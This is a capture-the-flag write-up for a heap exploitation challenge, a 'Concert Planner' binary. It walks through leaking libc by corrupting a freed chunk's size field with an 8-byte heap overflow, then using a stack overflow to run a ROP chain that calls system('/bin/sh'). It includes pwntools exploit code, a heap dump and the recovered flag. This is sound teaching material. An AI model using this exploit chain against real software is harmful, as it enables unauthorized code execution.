# allocate-1

```
--------------------------------------------------------------------------------
Concert Planner v.2600
--------------------------------------------------------------------------------
--------------------------------------------------------------------------------
1. Create a music concert
2. Edit concert details
3. Delete concert
4. View event details
5. Exit
--------------------------------------------------------------------------------
Choice >>>
```

The execution of this binary is fairly straightforward.  There are functions `create()`, `edit()`, `delete()`, and `view()` which implement the functions `malloc()`, `read()`, `free()`, and `printf()` respectively.

The `terminate()` function (menu option 5), looks like this:

```c
char buf[0x70];
read(stdin, &buf, 0x90);
return;
```

This is an obvious buffer overflow, which would give us space for three arbitrary returns if we use ROP.  Thus, the goal of this challenge is to leak libc using the heap and perform a ret2system attack.

Start with allocating three chunks on the heap, filling them with random junk.

```py
p.recvuntil(b'Choice')
p.sendline(b'1') # create
p.sendline(b'0') # index 0
p.send(cyclic(0x88))

p.recvuntil(b'Choice')
p.sendline(b'1') # create
p.sendline(b'1') # index 1
p.send(cyclic(0x88))

p.recvuntil(b'Choice')
p.sendline(b'1') # create
p.sendline(b'2') # index 2
p.send(cyclic(0x88))
```

Next, delete the middle one.

```py
p.recvuntil(b'Choice')
p.sendline(b'3') # delete
p.sendline(b'1') # index 1
```

The freed chunk at index 1 was moved into the `unsorted` bin and contains `fd` and `bk` pointers to `main_arena+88`, which is in libc.

```
0x62f836b37000  0x0000000000000000      0x0000000000000091      ................
0x62f836b37010  0x6161616261616161      0x6161616461616163      aaaabaaacaaadaaa
0x62f836b37020  0x6161616661616165      0x6161616861616167      eaaafaaagaaahaaa
0x62f836b37030  0x6161616a61616169      0x6161616c6161616b      iaaajaaakaaalaaa
0x62f836b37040  0x6161616e6161616d      0x616161706161616f      maaanaaaoaaapaaa
0x62f836b37050  0x6161617261616171      0x6161617461616173      qaaaraaasaaataaa
0x62f836b37060  0x6161617661616175      0x6161617861616177      uaaavaaawaaaxaaa
0x62f836b37070  0x6261617a61616179      0x6261616362616162      yaaazaabbaabcaab
0x62f836b37080  0x6261616562616164      0x6261616762616166      daabeaabfaabgaab
0x62f836b37090  0x6261616962616168      0x0000000000000091      haabiaab........         <-- BinType.UNSORTED[all][0]
0x62f836b370a0  0x00007b14d57c4b78      0x00007b14d57c4b78      xK|..{..xK|..{..
0x62f836b370b0  0x6161616661616165      0x6161616861616167      eaaafaaagaaahaaa
0x62f836b370c0  0x6161616a61616169      0x6161616c6161616b      iaaajaaakaaalaaa
0x62f836b370d0  0x6161616e6161616d      0x616161706161616f      maaanaaaoaaapaaa
0x62f836b370e0  0x6161617261616171      0x6161617461616173      qaaaraaasaaataaa
0x62f836b370f0  0x6161617661616175      0x6161617861616177      uaaavaaawaaaxaaa
0x62f836b37100  0x6261617a61616179      0x6261616362616162      yaaazaabbaabcaab
0x62f836b37110  0x6261616562616164      0x6261616762616166      daabeaabfaabgaab
0x62f836b37120  0x0000000000000090      0x0000000000000090      ................
0x62f836b37130  0x6161616261616161      0x6161616461616163      aaaabaaacaaadaaa
0x62f836b37140  0x6161616661616165      0x6161616861616167      eaaafaaagaaahaaa
0x62f836b37150  0x6161616a61616169      0x6161616c6161616b      iaaajaaakaaalaaa
0x62f836b37160  0x6161616e6161616d      0x616161706161616f      maaanaaaoaaapaaa
0x62f836b37170  0x6161617261616171      0x6161617461616173      qaaaraaasaaataaa
0x62f836b37180  0x6161617661616175      0x6161617861616177      uaaavaaawaaaxaaa
0x62f836b37190  0x6261617a61616179      0x6261616362616162      yaaazaabbaabcaab
0x62f836b371a0  0x6261616562616164      0x6261616762616166      daabeaabfaabgaab
0x62f836b371b0  0x6261616962616168      0x0000000000020e51      haabiaabQ.......         <-- Top chunk
```

If we had a view-after-free bug, we could easily leak the pointers now.  Unfortunately, we have no such bug.  Thankfully, there is an 8-byte overflow in the `edit()` function, which allows us to overwrite the metadata of adjacent chunks.

Edit the metadata of the middle chunk by overflowing the first one, setting the size field to 0x93 (size | prev_inuse | is_mapped).  This will tell `malloc()` not to clear the payload of the chunk when reallocating it.

```py
p.recvuntil(b'Choice')
p.sendline(b'2') # edit
p.sendline(b'0') # index 0
p.send(cyclic(0x88) + p64(0x93))
```

Reallocate the corrupted chunk.

```py
p.recvuntil(b'Choice')
p.sendline(b'1') # create
p.sendline(b'1') # index 1
p.sendline(b'')
```

View the chunk, and you will have successfully leaked libc.

```py
p.recvuntil(b'Choice')
p.sendline(b'4') # view
p.sendline(b'1') # index 1
```

Now all that's left is to perform a basic ret2system attack.

```py
p.recvuntil(b'Details: ')
p.recvline()
leak = int.from_bytes(b'\x78' + p.recvline().strip(), 'little')
log.info(f"main_arena+88: {hex(leak)}")
libc.address = leak - 88 - libc.sym['main_arena']
log.info(f"Libc base: {hex(libc.address)}")

p.recvuntil(b'Choice')
p.sendline(b'5') # exit

chain = cyclic(120)
chain += p64(r.find_gadget(['pop rdi', 'ret'])[0] + libc.address)
chain += p64(next(libc.search(b'/bin/sh\00')))
chain += p64(libc.sym['system'])

p.sendline(chain)
```

```
[*] main_arena+88: 0x7fd91daffb78
[*] Libc base: 0x7fd91d73b000
[*] Switching to interactive mode
 >>> Program terminating. Leave feedback >>> $ cat flag.txt
flag{If_UR_lucky_3n0ugh_2B_D1FF3r3nt_n3v3r_Chang3}
```
